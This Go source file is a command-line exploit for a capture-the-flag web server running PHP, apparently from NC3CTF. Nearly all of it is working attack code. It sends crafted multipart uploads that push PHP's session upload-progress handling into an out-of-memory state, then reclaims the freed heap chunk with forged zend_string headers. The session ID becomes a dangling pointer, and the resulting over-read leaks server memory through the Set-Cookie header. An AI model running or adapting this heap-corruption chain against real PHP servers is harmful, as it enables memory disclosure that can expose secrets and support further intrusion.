// Command dgwsoff drives the author's display_errors=0 heap chain against the
// NC3CTF "Den gode gamle web server" httpd, which the published PoC never
// leaks. The chain differs from the classic one only in where the OOM lands:
//
//	A: a 103-byte-name/8-byte-value group fills the id chunk's second last
//	   page, a group of 15000-byte fields fills the last page, and a 231-byte
//	   group trims free_pages to 0. The cookie buffer then OOMs inside
//	   php_url_encode, leaving PS(id) dangling with send_cookie=1.
//	B: BN fields of 231-byte values reclaim that chunk as a bin-256 run and
//	   either forge the id's zend_string length on page 511 (BB1/BF) or point
//	   PS(id) inside a live 231-byte string and forge the length there
//	   (-bvaloff/-bvallen), which yields a wide over-read in Set-Cookie.
//
// Both requests ride one keep-alive connection so they share a worker.
package main

import (
	"bufio"
	"crypto/tls"
	"flag"
	"fmt"
	"io"
	"net"
	"net/url"
	"os"
	"strings"
	"time"
)

type config struct {
	host    string
	port    int
	plain   bool
	path    string
	timeout time.Duration

	// A shape, from docs/DISPLAY_ERRORS_OFF.md section 3-4.
	aWarm   int // WARM_LEN: 60 makes the id live in the main chunk
	aW64    int // W64_LEN: 32 pushes PS(id) from page+0x00 to page+0x80
	aS      int // count of 103-byte-name / 8-byte-value fields
	aSNam   int // name length of those fields
	aSV     int // value length of those fields
	aNB     int // count of big fields
	aBL     int // big field value length
	aX      int // count of 231-byte trimmer fields
	aXL     int // trimmer field value length
	aFName  int // file part name length
	aFFile  int // file part filename length
	aFSize  int // file part content length
	aUlen   int // upload progress value length
	aPhnum  int // pre-A warm-up requests

	// B shape, section 5.2 and 6.3.
	bN      int   // count of 231-byte value fields
	bVL     int   // their value length
	bName   int   // name length for those fields
	bValOff int   // offset inside the value holding the forged length
	bValLen int   // forged zend_string length
	bBB1    int   // BB1 value length (0 disables)
	bBF     int   // BF value length (0 disables)
	bForge  int   // forged length for the page-511 variant
	bTailN  int   // B: trailing field name length (0 disables)
	bTailV  int   // B: trailing field value length
	bFile   int   // B: file part content length (0 disables)
	bFName  int   // B: file part name length
	bHdr    int   // 1 = write gc+h+len, 0 = write only the length
	dump    string
	check   bool
	bDo     string // which B variant: none, forge, shift
	single  bool   // send A and B on one keep-alive connection
}

func padName(prefix string, i, n int) string {
	s := fmt.Sprintf("%s%d", prefix, i)
	if len(s) < n {
		s += strings.Repeat("a", n-len(s))
	}
	return s[:n]
}

func part(b *strings.Builder, boundary, name, value string) {
	b.WriteString("--")
	b.WriteString(boundary)
	b.WriteString("\r\nContent-Disposition: form-data; name=\"")
	b.WriteString(name)
	b.WriteString("\"\r\n\r\n")
	b.WriteString(value)
	b.WriteString("\r\n")
}

func filePart(b *strings.Builder, boundary, name, filename, content string) {
	b.WriteString("--")
	b.WriteString(boundary)
	b.WriteString("\r\nContent-Disposition: form-data; name=\"")
	b.WriteString(name)
	b.WriteString("\"; filename=\"")
	b.WriteString(filename)
	b.WriteString("\"\r\nContent-Type: application/octet-stream\r\n\r\n")
	b.WriteString(content)
	b.WriteString("\r\n")
}

// buildA lays out the OOM-in-cookie request. PHP fires
// MULTIPART_EVENT_FILE_START -> php_session_rfc1867_update ->
// php_session_initialize -> send_cookie, so every memory-filling field has to
// precede the file part: by the time the cookie is encoded the heap has no free
// page and no bin-128 slot left, and the 121-byte encode buffer bails out.
func buildA(c config, boundary string) string {
	var b strings.Builder
	if c.aWarm > 0 {
		part(&b, boundary, "warmup", strings.Repeat("W", c.aWarm))
	}
	if c.aW64 > 0 {
		part(&b, boundary, "w64", strings.Repeat("Q", c.aW64))
	}
	for i := 0; i < c.aS; i++ {
		part(&b, boundary, padName("s", i, c.aSNam), strings.Repeat("v", c.aSV))
	}
	for i := 0; i < c.aNB; i++ {
		part(&b, boundary, fmt.Sprintf("b%03d", i), strings.Repeat("B", c.aBL))
	}
	for i := 0; i < c.aX; i++ {
		part(&b, boundary, fmt.Sprintf("x%03d", i), strings.Repeat("X", c.aXL))
	}
	part(&b, boundary, "PHPSESSID", psValue())
	part(&b, boundary, "PHP_SESSION_UPLOAD_PROGRESS", strings.Repeat("p", c.aUlen))
	if c.aFSize >= 0 {
		filePart(&b, boundary, padName("f", 0, c.aFName), padName("n", 0, c.aFFile), strings.Repeat("F", c.aFSize))
	}
	b.WriteString("--" + boundary + "--\r\n")
	return b.String()
}

// buildB lays out the reclaiming request. The forge variant needs BB1 first so
// a 256-page copy takes id-chunk pages 1-256, then BF whose live copy lands on
// pages 257-511 and overwrites page 511 with the forged header.
func buildB(c config, boundary string) string {
	var b strings.Builder
	val := strings.Repeat("V", c.bVL)
	// The reclaimed chunk is read as a zend_string: gc at -24, h at -16, len at
	// -8 relative to its data, so patch the whole 24-byte header, not just len.
	if c.bValOff > 0 && c.bValLen > 0 && c.bValOff+8 <= len(val) {
		raw := []byte(val)
		put := func(o int, v uint64) {
			for k := 0; k < 8 && o+k < len(raw); k++ {
				raw[o+k] = byte(v >> (8 * k))
			}
		}
		if c.bHdr == 0 {
			put(c.bValOff, uint64(c.bValLen))
		} else if c.bHdr == 2 {
			// gc, h and len at the very start of the value: this is the shape a
			// freed multipart temp needs so PS(id) can take the chunk over.
			put(c.bValOff, 0x4141414141414141)
			put(c.bValOff+8, 0)
			put(c.bValOff+16, uint64(c.bValLen))
		} else {
			if c.bValOff >= 24 {
				put(c.bValOff-24, 0x4141414141414141) // gc: refcount 1 + flags
			}
			if c.bValOff >= 16 {
				put(c.bValOff-16, 0) // h: precomputed hash, 0 = lazy
			}
			put(c.bValOff, uint64(c.bValLen))
		}
		if c.bValOff+8 < len(raw) {
			raw[c.bValOff+8] = 'V'
		}
		val = string(raw)
	}
	for i := 0; i < c.bN; i++ {
		part(&b, boundary, padName("v", i, c.bName), val)
	}
	if c.bBB1 > 0 {
		part(&b, boundary, "BB1", strings.Repeat("1", c.bBB1))
	}
	if c.bBF > 0 {
		bf := []byte(strings.Repeat("F", c.bBF))
		d := len(bf) - 1000
		if d-24 >= 0 {
			for k := 0; k < 8; k++ {
				bf[d-24+k] = 0x41
			}
			for k := 0; k < 8; k++ {
				bf[d-16+k] = 0
			}
			l := uint64(c.bForge)
			for k := 0; k < 8; k++ {
				bf[d-8+k] = byte(l >> (8 * k))
			}
			for k := 0; k < 1000 && d+k < len(bf); k++ {
				bf[d+k] = 'M'
			}
		}
		part(&b, boundary, "BF", string(bf))
	}
	if c.bTailN > 0 {
		part(&b, boundary, strings.Repeat("M", c.bTailN), strings.Repeat("v", c.bTailV))
	}
	if c.bFile > 0 && !bFileLast {
		filePart(&b, boundary, strings.Repeat("f", c.bFName), "x", strings.Repeat("z", c.bFile))
	}
	part(&b, boundary, "PHPSESSID", psValue())
	part(&b, boundary, "PHP_SESSION_UPLOAD_PROGRESS", strings.Repeat("p", c.aUlen))
	if c.bFile > 0 && bFileLast {
		filePart(&b, boundary, strings.Repeat("f", c.bFName), "x", strings.Repeat("z", c.bFile))
	}
	b.WriteString("--" + boundary + "--\r\n")
	return b.String()
}

// psValue builds the POST PHPSESSID field value, the string PHP turns into
// PS(id) through progress->sid.
func psValue() string {
	n := psLen
	if n < 1 {
		n = 1
	}
	ch := psCh
	if ch == "" {
		ch = "p"
	}
	return strings.Repeat(ch, n)
}

func request(body, boundary, path string) string {
	hdr := ""
	if sidLen > 0 {
		hdr = "Cookie: PHPSESSID=" + strings.Repeat(sidCh, sidLen) + "\r\n"
	}
	return "POST " + path + " HTTP/1.1\r\nHost: x\r\n" + hdr +
		"Content-Type: multipart/form-data; boundary=" +
		boundary + "\r\nContent-Length: " + fmt.Sprint(len(body)) +
		"\r\nConnection: keep-alive\r\n\r\n" + body
}

// sidLen is the supplied session-id length; PHP copies the cookie token into a
// zend_string whose chunk size is sidLen+25, so it decides which bin PS(id)
// is served from.
var sidLen int

// psLen/psCh size the POST field named PHPSESSID. In the multipart handler that
// field's value becomes progress->sid, and the first file part then does
// PS(id) = zend_string_copy(progress->sid), so this value, not the Cookie
// header, is what the reply echoes. bFileLast puts the file part after both
// fields, which is the order the handler needs.
var (
	psLen     int
	psCh      string
	sidCh     string
	bFileLast bool
)

func main() {
	c := config{}
	flag.StringVar(&c.host, "host", "127.0.0.1", "target host")
	flag.IntVar(&c.port, "port", 8370, "target port")
	flag.BoolVar(&c.plain, "plain", false, "plain HTTP instead of TLS")
	flag.StringVar(&c.path, "path", "/index.php", "request path")
	flag.DurationVar(&c.timeout, "timeout", 90*time.Second, "per-request timeout")
	flag.IntVar(&c.aWarm, "awarm", 0, "A warm-up field value length (60 for the shift variant)")
	flag.IntVar(&c.aW64, "aw64", 0, "A bin-64 shift field value length (32 for the shift variant)")
	flag.IntVar(&c.aS, "as", 62, "A: 103-byte-name/8-byte-value field count")
	flag.IntVar(&c.aSNam, "asn", 103, "A: name length of those fields")
	flag.IntVar(&c.aSV, "asv", 8, "A: value length of those fields")
	flag.IntVar(&c.aNB, "anb", 235, "A: big field count")
	flag.IntVar(&c.aBL, "abl", 15000, "A: big field value length")
	flag.IntVar(&c.aX, "ax", 208, "A: 231-byte trimmer field count")
	flag.IntVar(&c.aXL, "axl", 231, "A: trimmer field value length")
	flag.IntVar(&c.aFName, "afn", 103, "A: file part name length")
	flag.IntVar(&c.aFFile, "afen", 103, "A: file part filename length")
	flag.IntVar(&c.aFSize, "afs", 1, "A: file part content length (-1 drops the file part)")
	flag.IntVar(&c.aUlen, "aulen", 3, "A/B: upload progress value length")
	flag.IntVar(&c.aPhnum, "aphnum", 0, "warm-up GET requests before A")
	flag.IntVar(&c.bN, "bn", 160, "B: 231-byte value field count")
	flag.IntVar(&c.bVL, "bvl", 231, "B: value length")
	flag.IntVar(&c.bName, "bbn", 5, "B: field name length")
	flag.IntVar(&c.bValOff, "bvaloff", 0, "B: forged length offset in the value")
	flag.IntVar(&c.bValLen, "bvallen", 0, "B: forged zend_string length for the shift variant")
	flag.IntVar(&c.bBB1, "bbb1", 0, "B: BB1 value length (1048551)")
	flag.IntVar(&c.bBF, "bbf", 0, "B: BF value length (1041384)")
	flag.IntVar(&c.bForge, "bforge", 4000, "B: forged length for the BB1/BF variant")
	flag.IntVar(&c.bTailN, "btn", 0, "B: trailing field name length before PHPSESSID")
	flag.IntVar(&c.bTailV, "btv", 8, "B: trailing field value length")
	flag.IntVar(&c.bFile, "bfile", 0, "B: file part content length (0 disables)")
	flag.IntVar(&c.bFName, "bfn", 8, "B: file part name length")
	flag.IntVar(&sidLen, "sidlen", 0, "supplied Cookie PHPSESSID length (0 = none, PHP generates)")
	flag.StringVar(&sidCh, "sidch", "A", "fill character for the supplied PHPSESSID cookie token")
	flag.IntVar(&psLen, "pslen", 1, "POST PHPSESSID field value length (becomes PS(id))")
	flag.StringVar(&psCh, "psch", "p", "fill character for the POST PHPSESSID value")
	flag.BoolVar(&bFileLast, "border", false, "B: put the file part after PHPSESSID and the progress field")
	flag.IntVar(&c.bHdr, "bhdr", 1, "B: 1 = patch gc+h+len, 0 = patch only len")
	flag.StringVar(&c.dump, "dump", "", "write B response here")
	flag.BoolVar(&c.check, "check", false, "GET before and after B to show the worker survived")
	flag.StringVar(&c.bDo, "b", "none", "B variant: none, forge, shift")
	flag.BoolVar(&c.single, "single", false, "send A and B on one keep-alive connection")
	flag.Parse()

	switch c.bDo {
	case "forge":
		if c.bBB1 == 0 {
			c.bBB1 = 1048551
		}
		if c.bBF == 0 {
			c.bBF = 1041384
		}
	case "shift":
		if c.bValOff == 0 {
			c.bValOff = 0x78
		}
		if c.bValLen == 0 {
			c.bValLen = 0x4000
		}
	}

	boundary := strings.Repeat("S", 17)
	for i := 0; i < c.aPhnum; i++ {
		h, _ := exchange(c, "GET "+c.path+" HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
		_ = h
	}
	if c.single {
		pair(c, boundary)
		return
	}
	h1, b1 := exchange(c, request(buildA(c, boundary), boundary, c.path))
	fmt.Printf("A %s bytes=%d warns=%d cookie=%d\n", statusLine(h1), len(h1)+len(b1),
		strings.Count(b1, "Warning"), len(cookieOf(h1)))

	if c.check {
		h0, _ := exchange(c, "GET "+c.path+" HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
		fmt.Printf("C pre-B %s\n", statusLine(h0))
	}
	switch c.bDo {
	case "none":
	default:
		h2, b2 := exchange(c, request(buildB(c, boundary), boundary, c.path))
		ck := cookieOf(h2)
		dec, _ := url.QueryUnescape(ck)
		fmt.Printf("B %s bytes=%d warns=%d cookie=%d decoded=%d\n", statusLine(h2), len(h2)+len(b2),
			strings.Count(b2, "Warning"), len(ck), len(dec))
		if len(dec) > 32 {
			fmt.Printf("head %q\n", dec[:min(160, len(dec))])
			fmt.Printf("tail %q\n", dec[max(0, len(dec)-80):])
		}
		if c.check {
			h0, _ := exchange(c, "GET "+c.path+" HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
			fmt.Printf("C post-B %s\n", statusLine(h0))
		}
		if c.dump != "" {
			_ = os.WriteFile(c.dump, []byte(h2+"\r\n\r\n"+b2), 0o644)
		}
	}
}

// pair sends A and B on one keep-alive connection, which pins both requests to
// the same prefork worker on a multi-worker target. If A's reply closes the
// socket, B is retried on a fresh connection.
func pair(c config, boundary string) {
	conn, err := dial(c)
	if err != nil {
		fmt.Println("dial:", err)
		return
	}
	defer conn.Close()
	br := bufio.NewReaderSize(conn, 1<<20)
	h1, b1 := roundTrip(conn, br, c, request(buildA(c, boundary), boundary, c.path))
	fmt.Printf("A %s bytes=%d warns=%d cookie=%d\n", statusLine(h1), len(h1)+len(b1),
		strings.Count(b1, "Warning"), len(cookieOf(h1)))
	if c.bDo == "none" {
		return
	}
	h2, b2 := roundTrip(conn, br, c, request(buildB(c, boundary), boundary, c.path))
	if statusLine(h2) == "" {
		h2, b2 = exchange(c, request(buildB(c, boundary), boundary, c.path))
	}
	ck := cookieOf(h2)
	dec, _ := url.QueryUnescape(ck)
	fmt.Printf("B %s bytes=%d warns=%d cookie=%d decoded=%d\n", statusLine(h2), len(h2)+len(b2),
		strings.Count(b2, "Warning"), len(ck), len(dec))
	if len(dec) > 32 {
		fmt.Printf("head %q\n", dec[:min(160, len(dec))])
		fmt.Printf("tail %q\n", dec[max(0, len(dec)-80):])
	}
	if c.dump != "" {
		_ = os.WriteFile(c.dump, []byte(h2+"\r\n\r\n"+b2), 0o644)
	}
}

// roundTrip writes req and reads the reply on an existing connection, reading
// concurrently so a multi-gigabyte body does not deadlock against a slow reader.
func roundTrip(conn net.Conn, br *bufio.Reader, c config, req string) (string, string) {
	_ = conn.SetDeadline(time.Now().Add(2 * c.timeout))
	type res struct {
		h, b string
	}
	ch := make(chan res, 1)
	go func() {
		h, b := readResp(conn, br, c.timeout)
		ch <- res{h, b}
	}()
	if _, err := io.WriteString(conn, req); err != nil {
		r := <-ch
		return r.h + " (write: " + err.Error() + ")", r.b
	}
	r := <-ch
	return r.h, r.b
}

// exchange uses one connection per request: the OOM reply is HTTP/1.0 and
// closes, and the single prefork worker serves every connection anyway.
func exchange(c config, req string) (string, string) {
	conn, err := dial(c)
	if err != nil {
		return "dial: " + err.Error(), ""
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(2 * c.timeout))
	// Read while writing: an OOM reply can arrive and close while a multi-gigabyte
	// body is still going out, and a blocked write would otherwise lose it.
	type res struct {
		h, b string
	}
	ch := make(chan res, 1)
	go func() {
		br := bufio.NewReaderSize(conn, 1<<20)
		h, b := readResp(conn, br, c.timeout)
		ch <- res{h, b}
	}()
	if _, err := io.WriteString(conn, req); err != nil {
		r := <-ch
		return r.h + " (write: " + err.Error() + ")", r.b
	}
	r := <-ch
	return r.h, r.b
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

func max(a, b int) int {
	if a > b {
		return a
	}
	return b
}

func dial(c config) (net.Conn, error) {
	addr := net.JoinHostPort(c.host, fmt.Sprint(c.port))
	if c.plain {
		return net.DialTimeout("tcp", addr, c.timeout)
	}
	return tls.Dial("tcp", addr, &tls.Config{InsecureSkipVerify: true})
}

func statusLine(h string) string {
	if i := strings.Index(h, "\r\n"); i >= 0 {
		return h[:i]
	}
	return h
}

func cookieOf(h string) string {
	lower := strings.ToLower(h)
	i := strings.Index(lower, "set-cookie: phpsessid=")
	if i < 0 {
		return ""
	}
	rest := h[i+len("set-cookie: phpsessid="):]
	if j := strings.IndexAny(rest, ";\r\n"); j >= 0 {
		return rest[:j]
	}
	return rest
}

// readResp reads one response. With KeepAlive Off the server closes after each
// reply, so a missing Content-Length means "read to EOF".
func readResp(conn net.Conn, br *bufio.Reader, to time.Duration) (string, string) {
	_ = conn.SetReadDeadline(time.Now().Add(to))
	var raw []byte
	tmp := make([]byte, 64*1024)
	for !strings.Contains(string(raw), "\r\n\r\n") {
		n, err := br.Read(tmp)
		raw = append(raw, tmp[:n]...)
		if err != nil {
			return string(raw), ""
		}
	}
	sep := strings.Index(string(raw), "\r\n\r\n")
	head := string(raw[:sep])
	body := string(raw[sep+4:])
	want := contentLength(head)
	for want >= 0 && len(body) < want {
		n, err := br.Read(tmp)
		body += string(tmp[:n])
		if err != nil {
			break
		}
	}
	if want < 0 {
		for {
			n, err := br.Read(tmp)
			body += string(tmp[:n])
			if err != nil || n == 0 {
				break
			}
		}
	}
	return head, body
}

func contentLength(head string) int {
	lower := strings.ToLower(head)
	i := strings.Index(lower, "content-length:")
	if i < 0 {
		return -1
	}
	rest := head[i+len("content-length:"):]
	if j := strings.Index(rest, "\r\n"); j >= 0 {
		rest = rest[:j]
	}
	n := 0
	for _, ch := range strings.TrimSpace(rest) {
		if ch < '0' || ch > '9' {
			return -1
		}
		n = n*10 + int(ch-'0')
	}
	return n
}
